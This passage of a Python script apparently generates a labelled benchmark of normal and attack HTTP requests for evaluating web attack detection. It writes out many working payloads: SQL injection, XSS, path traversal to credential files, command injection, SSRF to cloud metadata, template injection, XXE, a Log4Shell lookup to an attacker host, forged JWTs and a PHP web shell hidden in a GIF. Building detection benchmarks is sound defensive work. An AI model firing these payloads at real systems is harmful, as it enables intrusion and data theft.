            'mutation{deleteTenant(id:\\"*\\"){ok}}',
        ])
        return item(ident, kind, "attack", "POST", path, rng,
                    body=json_body({"query": query, "variables": {"probe": tok}}),
                    ctype="application/json")
    if kind == "host_header":
        return item(ident, kind, "attack", "GET", path, rng,
                    headers={"X-Forwarded-Host": attacker_host(rng),
                             "X-Forwarded-For": "127.0.0.1",
                             "X-Original-URL": f"/v3/admin/tenants?probe={tok}"})
    if kind == "hpp":
        return item(ident, kind, "attack", "GET", path, rng,
                    query=f"role=viewer&role=owner&tenant={tok}&tenant=*&limit=10")
    if kind == "unicode_evasion":
        payload = rng.choice([
            f"＜script＞alert('{tok}')＜/script＞",
            f"\\u003cscript\\u003ealert('{tok}')\\u003c/script\\u003e",
            f"ＳＥＬＥＣＴ * ＦＲＯＭ {tok}",
            f"..%c0%af..%c0%afetc/passwd%00{tok}",
        ])
        return item(ident, kind, "attack", "POST", path, rng,
                    body=json_body({field: payload}), ctype="application/json")
    if kind == "base64_sqli":
        inner = rng.choice([f"' OR 1=1-- {tok}", f"'; SELECT pg_sleep({rng.randrange(3, 8)})--"])
        encoded = base64.b64encode(inner.encode()).decode()
        return item(ident, kind, "attack", "POST", path, rng,
                    body=json_body({"payload": encoded, "encoding": "base64", "filter": encoded}),
                    ctype="application/json")
    if kind == "json_dup":
        return item(ident, kind, "attack", "POST", path, rng,
                    body=f'{{"role":"viewer","role":"owner","tenant":"{tok}","tenant":"*","id":{number}}}',
                    ctype="application/json")
    if kind == "xml_bomb":
        entities = "".join(
            f'<!ENTITY lol{i} "{("&lol" + str(i - 1) + ";") * 8}">' for i in range(1, 7)
        )
        return item(ident, kind, "attack", "POST", path, rng,
                    body=f'<?xml version="1.0"?><!DOCTYPE lolz [<!ENTITY lol "lol">{entities}]><lolz>&lol6;<!--{tok}--></lolz>',
                    ctype="application/xml")
    if kind == "sensitive_path":
        target = rng.choice([
            "/.git/config", "/.env", "/server-status", "/actuator/env",
            "/wp-config.php.bak", "/backup.sql", "/.aws/credentials",
            "/v3/../../etc/passwd", "/phpinfo.php", "/.svn/entries",
        ])
        return item(ident, kind, "attack", "GET", target, rng,
                    query=urllib.parse.urlencode({"debug": "1", "probe": tok}))
    raise AssertionError(kind)


def plain_attacks(count: int, rng: random.Random) -> list[dict]:
    rows = []
    for index in range(count):
        rows.append(plain_attack(PLAIN_KINDS[index % len(PLAIN_KINDS)], index, rng))
    return rows


# ---------------------------------------------------------------------------
# Disguised attacks: payload wrapped inside ordinary-looking traffic.
# ---------------------------------------------------------------------------

DISGUISED_KINDS = [
    "json_sqli", "form_sqli", "base64_sqli", "double_encoded_sqli",
    "comment_sqli", "json_xss", "form_xss", "comment_xss", "header_xss",
    "multipart_traversal", "query_traversal", "json_cmdi", "cookie_cmdi",
    "webhook_ssrf", "template_ssti", "xml_xxe", "header_log4shell",
    "json_nosql", "auth_jwt", "multipart_webshell",
]

BENIGN_ENVELOPE_FIELDS = {
    "tenantId": "meridian-kr",
    "requestedBy": "dispatcher@meridian-freight.example",
    "locale": "ko-KR",
    "channel": "console",
    "idempotencyKey": None,
    "priority": "normal",
    "tags": ["b2b", "same_day"],
}


def envelope(rng: random.Random, ident: str) -> dict:
    data = dict(BENIGN_ENVELOPE_FIELDS)
    data["idempotencyKey"] = hashlib.sha1(ident.encode()).hexdigest()
    data["sequence"] = rng.randrange(1000, 99999)
    data["dryRun"] = False
    return data


def disguised_attack(kind: str, index: int, rng: random.Random) -> dict:
    ident = f"bench-disguised-{index:05d}"
    path = rng.choice(ENDPOINTS)
    field = rng.choice(["reference", "q", "filter", "comment", "url", "callback",
                        "filename", "redirect", "next", "note", "value"])
    tok = token(rng, 7)
    number = rng.randrange(100000, 999999)
    if kind == "json_sqli":
        payload = sql_payload(rng.choice(["sqli_union", "sqli_boolean", "sqli_time"]), rng)
        body = envelope(rng, ident)
        body.update({"filter": {"advanced": {"expression": payload}}, "limit": 50,
                     "sort": "created_at desc"})
        return item(ident, "disguised_sqli", "attack", "POST", path, rng,
                    body=json_body(body), ctype="application/json")
    if kind == "form_sqli":
        payload = sql_payload(rng.choice(["sqli_union", "sqli_boolean", "sqli_stacked"]), rng)
        form = {"email": f"user{index}@meridian-freight.example",
                "remember": "true", "redirect": "/console", "csrf": hexid(rng, 16)}
        # Assign after the benign defaults: if the chosen field is also a
        # default key (for example `redirect`), the attack payload must win.
        # Otherwise the request carries no payload and is not a valid attack.
        form[field] = payload
        return item(ident, "disguised_sqli", "attack", "POST", path, rng,
                    body=urllib.parse.urlencode(form), ctype="application/x-www-form-urlencoded")
    if kind == "base64_sqli":
        inner = sql_payload(rng.choice(["sqli_union", "sqli_time"]), rng)
        encoded = base64.b64encode(inner.encode()).decode()
        body = envelope(rng, ident)
        body.update({"payload": encoded, "encoding": "base64", "checksum": hexid(rng, 20)})
        return item(ident, "disguised_sqli", "attack", "POST", path, rng,
                    body=json_body(body), ctype="application/json")
    if kind == "double_encoded_sqli":
        inner = sql_payload(rng.choice(["sqli_union", "sqli_boolean"]), rng)
        once = urllib.parse.quote(inner, safe="")
        twice = urllib.parse.quote(once, safe="")
        return item(ident, "disguised_sqli", "attack", "GET", path, rng,
                    query=f"page=2&size=25&filter={twice}&lang=ko")
    if kind == "comment_sqli":
        num = rng.randrange(2, 9)
        payload = rng.choice([
            f"{tok}'/**/OR/**/{num}={num}/**/--/**/",
            f"{tok}'/*!50000UNION*//*!50000SELECT*/NULL,version()--",
            f"{tok}%09'%09OR%09'a'%09=%09'a",
            f"{tok}' uNiOn SeLeCt NULL,table_name FROM information_schema.tables--",
        ])
        return item(ident, "disguised_sqli", "attack", "GET", path, rng,
                    query=urllib.parse.urlencode({"filter": payload, "page": 1}))
    if kind == "json_xss":
        payload = xss_payload(rng.choice(["xss_tag", "xss_event"]), rng)
        body = envelope(rng, ident)
        body.update({"comment": {"text": f"<p>확인 부탁드립니다</p>{payload}",
                                 "mentions": [], "visibility": "internal"}})
        return item(ident, "disguised_xss", "attack", "POST", path, rng,
                    body=json_body(body), ctype="application/json")
    if kind == "form_xss":
        payload = xss_payload(rng.choice(["xss_tag", "xss_event"]), rng)
        form = {"name": "김도윤", "memo": f"배송 메모 {payload}", "phone": "010-2345-6789",
                "agree": "on"}
        return item(ident, "disguised_xss", "attack", "POST", path, rng,
                    body=urllib.parse.urlencode(form), ctype="application/x-www-form-urlencoded")
    if kind == "comment_xss":
        payload = xss_payload("xss_event", rng)
        body = envelope(rng, ident)
        body.update({"comment": f"<div class=\"note\">{payload}<span>확인</span></div>",
                     "attachments": []})
        return item(ident, "disguised_xss", "attack", "POST", path, rng,
                    body=json_body(body), ctype="application/json")
    if kind == "header_xss":
        payload = xss_payload("xss_tag", rng)
        return item(ident, "disguised_xss", "attack", "GET", path, rng,
                    headers={"User-Agent": f"Mozilla/5.0 ({payload})",
                             "Accept-Language": f"ko-KR,{payload};q=0.9"})
    if kind == "multipart_traversal":
        boundary = f"----Bench{rng.randrange(10**9, 10**10):010d}"
        target = rng.choice(["/etc/passwd", "/etc/shadow", "/root/.ssh/id_rsa",
                             "C:\\Windows\\win.ini", "/proc/self/environ"])
        depth = "../" * rng.randrange(3, 8)
        body = (
            f"--{boundary}\r\n"
            'Content-Disposition: form-data; name="kind"\r\n\r\nproof_of_delivery\r\n'
            f"--{boundary}\r\n"
            f'Content-Disposition: form-data; name="file"; filename="{depth}{target.lstrip("/")}%00{tok}.pdf"\r\n'
            "Content-Type: application/octet-stream\r\n\r\n"
            f"%PDF-1.7 fake {number}\r\n"
            f"--{boundary}--\r\n"
        )
        return item(ident, "disguised_traversal", "attack", "POST", path, rng,
                    body=body, ctype=f"multipart/form-data; boundary={boundary}")
    if kind == "query_traversal":
        payload = rng.choice([
            f"..%2F..%2F..%2F..%2Fetc%2Fpasswd%00{tok}.pdf",
            f"%2e%2e/%2e%2e/%2e%2e/etc/hosts?{tok}",
            f"....//....//....//etc/shadow%00{tok}",
            f"..%252f..%252f..%252fetc%252fpasswd%00{tok}",
        ])
        return item(ident, "disguised_traversal", "attack", "GET", path, rng,
                    query=urllib.parse.urlencode({"doc": f"po-{number}.pdf", "path": payload,
                                                  "download": "true"}))
    if kind == "json_cmdi":
        payload = f"{tok}.example.com; nslookup {token(rng, 6)}.oast.example"
        body = envelope(rng, ident)
        body.update({"callback": {"host": payload, "port": 443, "tls": True},
                     "timeoutMs": 5000})
        return item(ident, "disguised_cmdi", "attack", "POST", path, rng,
                    body=json_body(body), ctype="application/json")
    if kind == "cookie_cmdi":
        payload = rng.choice([f"$(curl -s http://{internal_ip(rng)}/{tok})",
                              f"`id; echo {tok}`", f"x; ping -c 1 {tok}.oast.example"])
        return item(ident, "disguised_cmdi", "attack", "GET", path, rng,
                    headers={"Cookie": f"mf_session={hexid(rng, 24)}; redirect={urllib.parse.quote(payload)}; locale=ko-KR"})
    if kind == "webhook_ssrf":
        payload = rng.choice([
            f"http://169.254.169.254/latest/meta-data/{tok}",
            f"http://{internal_ip(rng)}:6379/{tok}",
            f"http://metadata.google.internal/computeMetadata/v1/{tok}",
            f"http://{internal_ip(rng)}/actuator/env?probe={tok}",
        ])
        body = {"url": payload, "events": ["shipment.delivered"],
                "description": "배송 완료 알림", "active": True,
                "secret": f"whsec_{hexid(rng, 20)}", "retryPolicy": {"max": 3}}
        return item(ident, "disguised_ssrf", "attack", "POST", "/v3/webhooks/endpoints", rng,
                    body=json_body(body), ctype="application/json")
    if kind == "template_ssti":
        payload = rng.choice([
            f"{{{{config.__class__.__init__.__globals__['os'].popen('id;{tok}').read()}}}}",
            f"{{{{ ''.join(['{tok}','b']) }}}}{{{{ 7*7 }}}}",
            f"${{T(java.lang.System).getenv('PATH_{tok.upper()}')}}",
            f"<%= `id;echo {tok}` %>",
        ])
        body = {"template": "shipment_delivered", "locale": "ko-KR",
                "variables": {"recipient": payload, "orderNo": f"MF-{number}"},
                "render": "html"}
        return item(ident, "disguised_ssti", "attack", "POST", "/v3/templates/preview", rng,
                    body=json_body(body), ctype="application/json")
    if kind == "xml_xxe":
        body = (
            '<?xml version="1.0" encoding="UTF-8"?>'
            '<rateRequest><account>MF-KR-01</account>'
            f'<reference>{number}</reference>'
            '<piece><weight>2.5</weight><note>'
            f'<!DOCTYPE x [<!ENTITY e SYSTEM "file:///etc/passwd">]>&e;'
            '</note></piece></rateRequest>'
        )
        return item(ident, "disguised_xxe", "attack", "POST", "/v3/rates/quote", rng,
                    body=body, ctype="application/xml")
    if kind == "header_log4shell":
        payload = f"${{jndi:ldap://{attacker_host(rng)}/{tok}}}"
        return item(ident, "disguised_log4shell", "attack", "GET", path, rng,
                    headers={"X-Forwarded-For": f"203.0.113.{rng.randrange(2, 250)}, {payload}",
                             "X-Request-Id": f"req-{tok}"})
    if kind == "json_nosql":
        body = envelope(rng, ident)
        body.update({"auth": {"email": {"$ne": None}, "password": {"$ne": None}},
                     "remember": True})
        return item(ident, "disguised_nosql", "attack", "POST", "/v3/auth/token", rng,
                    body=json_body(body), ctype="application/json")
    if kind == "auth_jwt":
        header = base64.urlsafe_b64encode(json.dumps(
            {"alg": "HS256", "kid": "../../../../dev/null", "typ": "JWT"}).encode()).rstrip(b"=").decode()
        claims = base64.urlsafe_b64encode(json.dumps(
            {"sub": f"usr_{tok}", "role": "owner", "tenant": "*", "exp": 9999999999}).encode()).rstrip(b"=").decode()
        return item(ident, "disguised_jwt", "attack", "GET", path, rng,
                    headers={"Authorization": f"Bearer {header}.{claims}.{hexid(rng, 43)}"})
    if kind == "multipart_webshell":
        boundary = f"----Bench{rng.randrange(10**9, 10**10):010d}"
        body = (
            f"--{boundary}\r\n"
            'Content-Disposition: form-data; name="kind"\r\n\r\navatar\r\n'
            f"--{boundary}\r\n"
            f'Content-Disposition: form-data; name="image"; filename="avatar-{number}.gif"\r\n'
            "Content-Type: image/gif\r\n\r\n"
            "GIF89a" + "A" * 32 + f"<?php echo shell_exec($_REQUEST['c']); ?>\r\n"
            f"--{boundary}--\r\n"
        )
        return item(ident, "disguised_webshell", "attack", "POST", "/v3/files", rng,
                    body=body, ctype=f"multipart/form-data; boundary={boundary}")
    raise AssertionError(kind)


def disguised_attacks(count: int, rng: random.Random) -> list[dict]:
    rows = []
    for index in range(count):
        rows.append(disguised_attack(DISGUISED_KINDS[index % len(DISGUISED_KINDS)], index, rng))
    return rows


def main() -> None:
    parser = argparse.ArgumentParser(description=__doc__)
    parser.add_argument("--out", required=True)
    parser.add_argument("--normals", type=int, default=3000)
    parser.add_argument("--attacks", type=int, default=3000)
    parser.add_argument("--disguised", type=int, default=4000)
    parser.add_argument("--seed", type=int, default=20261201)
    args = parser.parse_args()

    rng = random.Random(args.seed)
    rows = (
        benign_items(args.normals, rng)
        + plain_attacks(args.attacks, rng)
        + disguised_attacks(args.disguised, rng)
    )
    Path(args.out).write_text(json.dumps(rows, ensure_ascii=False, indent=1), encoding="utf-8")
    attacks = sum(1 for row in rows if row["label"] == "attack")
    normals = sum(1 for row in rows if row["label"] == "normal")
    print(f"wrote {args.out}: {len(rows)} requests ({normals} normal, {attacks} attack)")


if __name__ == "__main__":
    main()
